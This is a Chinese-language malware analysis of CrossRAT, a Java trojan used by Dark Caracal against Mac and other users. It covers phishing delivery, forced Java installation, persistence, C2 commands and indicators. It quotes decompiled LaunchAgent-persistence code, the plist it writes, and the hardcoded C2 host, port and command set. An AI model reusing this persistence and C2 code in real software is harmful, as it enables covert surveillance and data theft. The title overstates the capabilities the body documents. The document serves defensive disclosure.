# [APT] Dark Caracal组织OSX.CrossRAT钓鱼诱导Mac用户安装Java运行环境与伪装文档开启实时桌面流与键盘监听案

* **攻击类型**：跨平台 APT 间谍软件与高危权限诱导（基于钓鱼文档宏指令与社会工程学诱导安装 Java 运行环境及恶意 JAR 载荷，绕过系统防护实现 macOS 持久化、屏幕截屏窃密与按键监听）
* **活跃时间与地区**：2017 年 3 月起观测到相关样本活动（CrossRAT 样本最后修改时间为 2017 年 3 月，2018 年 1 月由 EFF、Lookout 与 Objective-See/Jamf 公开披露；Dark Caracal 整体行动最早可追溯至 2012 年 1 月） · 全球 21 个以上国家（覆盖北美、欧洲、中东及亚洲；针对政府、军方、公用事业、金融机构、制造业、国防承包商、记者、活动人士及医疗与教育从业者） · Lookout 与 EFF 在整个 Dark Caracal 行动中观测到数千名受害者、数百 GB 被窃数据（仅 `adobeair[.]net` 单个 C2 即含 81 GB 被窃数据），并在 `hmar6.jar` 初次上传 VirusTotal 时检出率仅 `1/59`
* **涉事软件与样本**：
  * **恶意家族**：`CrossRAT`（版本号 `0.1`，跨平台 Java 远程控制木马，同时支持 Windows、macOS/OSX、Linux 及 SunOS 检测）
  * **伪装载体**：恶意钓鱼文档（开启宏后下载载荷）及伪装正常文件/项目的 Java 归档（`hmar6.jar`，222,543 字节）；持久化副本伪装名为 `mediamgrs.jar` 与 `mediamgrs.plist` / `mediamgrs.desktop`
  * **关联技术栈与库**：依赖目标主机预装或被诱导安装的 Java 运行环境（JRE）；内嵌开源 `org.jnativehook`（Java 全局键盘/鼠标原生钩子库）与 `org.a.a.a`（基于 Apache Commons IO 的文件操作库）
  * **C2 与关联基础设施**：硬编码 C2 域名 `flexberry.com`，端口 `2223`（Activity/Campaign 标识为 `GROUP2`）；发现样本时亦关联调查域名 `axroot[.]com`
  * **样本哈希**：
    * `hmar6.jar` / `~/Library/mediamgrs.jar`：MD5 `85b794e080d83a91e904b97769e1e770`
    * Check Point 收录 CrossRAT 样本：SHA-1 `7e60c8ae77e20fbd7699187d0baf9ed0477e72f3`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：鱼叉钓鱼与社交诱导投递

* **行为序列与强迫交互**：
  1. 攻击者（Dark Caracal，基础设施追踪指向黎巴嫩贝鲁特安全总局大楼相关设施）主要通过社交媒体接触、鱼叉式网络钓鱼（Spear-Phishing）以及少量物理接触方式锁定目标终端与账号。
  2. 在桌面端投递路径中，攻击者向目标发送携带恶意宏的钓鱼文档；一旦用户在办公软件中启用宏，文档内嵌恶意代码即触发远程下载并投递 CrossRAT（`.jar` 归档）。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**
> * 据 EFF/Lookout 报告及 Check Point 技术百科披露，攻击者主要依赖社交媒体私信、鱼叉钓鱼邮件及恶意文档诱导目标交互——一旦受害者在钓鱼文档中点击「启用宏（macros enabled）」，隐藏脚本即自动下载并执行后续 CrossRAT 载荷。

#### 阶段 2：诱导补齐 Java 环境与执行伪装 JAR 载荷

* **行为序列与强迫交互**：
  1. 由于 CrossRAT 基于 Java 编写，而新版 macOS（如 macOS High Sierra）默认不再预装 Java 运行环境，若目标 Mac 尚未安装 Java，攻击者需先通过社工话术胁迫/诱导缺乏安全意识的用户自行下载安装 Java 环境（若目标机器已安装 Java，则可直接跳过此步运行）。
  2. 用户双击或在终端触发运行伪装文档/附件的恶意 JAR 文件（如 `hmar6.jar`），进入 `crossrat.client.main(String args[])` 主逻辑。
  3. 样本首先通过 `a` 包检测当前操作系统（读取 `System.getProperty("os.name")` 并调用 `/usr/bin/sw_vers`、`uname -a` 及 Linux `/etc/os-release` 等确认系统版本与内核架构）。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**
> * Objective-See/Jamf 研究员 Patrick Wardle 指出，若目标 Mac 未预装 Java，攻击者需诱导或胁迫普通用户先完成 Java 环境安装（"coerce a naive user to install Java first"），随后即使在最新版 macOS（High Sierra）上 CrossRAT 也可直接运行。

![阶段 2 实景（报告原图）：JD-GUI 反编译 hmar6.jar 显示 crossrat/client.class 主入口与包结构](../../assets/report_screenshots/p1_perm/www-jamf-com-4dc5b76f58_47953de7.png)

#### 阶段 3：免提权拷贝驻留与 LaunchAgent 开机自启持久化

* **行为序列与强迫交互**：
  1. 识别为 macOS 系统后，CrossRAT 构建安装路径（优先尝试写入 `/usr/var/mediamgrs.jar`；若无系统目录写入权限，则自动回退至当前用户主目录下的 `$HOME/Library/mediamgrs.jar`），调用 `org.a.a.a.b.a` 将自身完整复制过去，并同步修改目标文件的时间戳（`utimes`）使其与原始文件一致以掩盖落盘痕迹。
  2. 随后调用 `b/c.class` 在持久化目录创建 macOS LaunchAgent 属性列表文件：若当前进程非 `root` 用户，则写入用户级自启目录 `~/Library/LaunchAgents/mediamgrs.plist`（无需管理员密码即可完成），并设置 `RunAtLoad` 与 `ProgramArguments` 为 `java -jar /Users/<user>/Library/mediamgrs.jar`；若为 `root` 则写入 `/Library/LaunchAgents/mediamgrs.plist`。
  3. （跨平台分支对照：Windows 下拷贝至 `%AppData%\Local\Temp\mediamgrs.jar` 并写入注册表 `HKCU\Software\Microsoft\Windows\CurrentVersion\Run\`；Linux 下拷贝至 `/usr/var/mediamgrs.jar` 并写入 `$HOME/.config/autostart/mediamgrs.desktop`。）
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（全程后台静默执行）。

![阶段 3 实景（报告原图）：JD-GUI 反编译 b/c.class 生成 ~/Library/LaunchAgents/mediamgrs.plist 实现开机自启](../../assets/report_screenshots/p1_perm/www-jamf-com-4dc5b76f58_7e832b93.png)

#### 阶段 4：C2 回连、桌面实时截屏外传、文件系统控制与键盘监听模块预置

* **行为序列与强迫交互**：
  1. 持久化完成后，CrossRAT 通过 TCP Socket 连接硬编码 C2 服务器 `flexberry.com:2223`，利用 `Preferences.userRoot()` 生成并读取本地持久化 `UID`（UUID），同时上报操作系统名称与版本、`user.name^hostname`、活动分组 `GROUP2` 及版本号 `0.1`。
  2. 接收 C2 下发指令（以 `@###` 开头、`@0000`–`@0009` 区分指令类型、`$#@` 分隔参数、`&&&` 结尾）并执行全面端侧监控与文件控制：
     * **桌面屏幕抓取窃密（`@0008`）**：实例化 `crossrat/j.class`，调用 `java.awt.Robot().createScreenCapture` 抓取当前桌面屏幕，以随机文件名临时保存为 `.jpg` 文件并外传至 `flexberry.com:2223`。
     * **文件系统全量读写与删除（`@0000`–`@0006`）**：枚举根目录及指定目录文件清单，创建空白文件、复制/移动文件，并按偏移读取或写入任意本地文件内容。
     * **任意可执行载荷/文档拉起（`@0009`）**：在 macOS 与 Linux 上调用 `Desktop.getDesktop().open(localFile)` 打开指定文件；在 Windows 上调用 `rundll32 url.dll,FileProtocolHandler` 加载恶意 DLL 或启动任意二进制程序。
     * **全局键盘与鼠标监听能力（`jnativehook`）**：恶意归档内完整打包开源 `org.jnativehook` 原生钩子库以实现低层系统级全局键盘与鼠标事件捕获（Keylogging）；Check Point 百科将其列为 CrossRAT 键盘监听组件，同时 Objective-See 对 `0.1` 版 `hmar6.jar` 样本反编译指出主类尚未直接调用该包，表明该版本处于持续迭代完善阶段。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（C2 静默控制回传阶段）。

---

### 真实样本静态逆向与代码对抗特征

* **跨平台操作系统指纹识别（`a/c.class` 与 `crossrat/e.class`）**：
  * 先通过 `System.getProperty("os.name")` 粗筛平台，再针对 macOS 读取执行 `/usr/bin/sw_vers` 精确获取 `ProductName` / `ProductVersion` / `BuildVersion`，并调用 `uname -a` 提取内核架构；针对 Linux 读取 `/etc/os-release` 与 `/etc/lsb-release`，字符串表覆盖 Alpine、Arch、Debian、Kali、Ubuntu、RedHat 等数十种发行版。
* **macOS LaunchAgent 持久化生成代码（`b/c.class`）**：

```java
private static File b()
{
  String s = System.getProperty("user.home");
  if(a.c.b().a() != a.c.a && (new BufferedReader(new InputStreamReader(
    Runtime.getRuntime().exec("whoami").getInputStream()))).readLine().equals("root"))
  {
    s = "";
  }
  return new File((new StringBuilder(String.valueOf(s))).append("/Library/LaunchAgents/").toString());
}
```

生成 `~/Library/LaunchAgents/mediamgrs.plist` 内容结构：

```xml
<plist version="1.0">
<dict>
	<key>Label</key>
	<string>mediamgrs</string>
	<key>ProgramArguments</key>
	<array>
		<string>java</string>
		<string>-jar</string>
		<string>/Users/user/Library/mediamgrs.jar</string>
	</array>
	<key>RunAtLoad</key>
	<true/>
</dict>
</plist>
```

* **C2 硬编码配置与指令协议（`crossrat/k.class` 与 `crossrat/client.class`）**：

```java
public static String b = "flexberry.com"; // C2 Server
public static int c = 2223; // C2 Port
public static String d = "$#@"; // Argument delimiter
public static String e = "^!@"; // delimiter within arguments
public static String i = "0.1"; // Version Number
public static String j = "GROUP2"; // Campaign name

// Server command prefixes
public static String m = "@0000"; // Enumerate root directories on the system. 0 args
public static String n = "@0001"; // Enumerate files on the system. 1 arg
public static String o = "@0002"; // Create blank file on system. 1 arg
public static String p = "@0003"; // Copy File. 2 args
public static String q = "@0004"; // Move file. 2 args
public static String r = "@0005"; // Write file contents. 4 args
public static String s = "@0006"; // Read file contents. 4 args
public static String t = "@0007"; // Heartbeat request. 0 args
public static String u = "@0008"; // Get screenshot. 0 args
public static String v = "@0009"; // Run a DLL (windows only). 1 arg
```

上线握手报文示例（来自 EFF/Lookout 报告）：

```text
5287249f-caa2-4b66-850c-49eedd46cf47$#@@0000$#@192.168.1.16$#@Windows 7$#@6.1$#@EFFuser^585948$#@0.1$#@GROUP2$#@&&&
```

* **屏幕截屏与非 Windows 端载荷触发逻辑（`crossrat/j.class` 与 `crossrat/i.class`）**：
  * 收到 `@0008` 指令时启动 `new j(crossrat.k.b, crossrat.k.c).start()`，通过 `java.awt.Robot().createScreenCapture` 抓图落盘后回传 C2。
  * 收到 `@0009` 指令时，在 macOS/Linux 分支通过 `Desktop.getDesktop().open(localFile)` 拉起目标文件；在 Windows 分支调用 `rundll32 url.dll,FileProtocolHandler <filepath>` 执行指定 DLL 或二进制文件。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Analyzing CrossRAT: macOS Persistence, Screen Streaming & Keylogging in Dark Caracal - Jamf / Objective-See](https://www.jamf.com/blog/analyzing-crossrat)
  * [Check Point macOS Malware Encyclopedia: CrossRAT LaunchAgent and jnativehook Analysis](https://macos.checkpoint.com/families/CrossRAT)
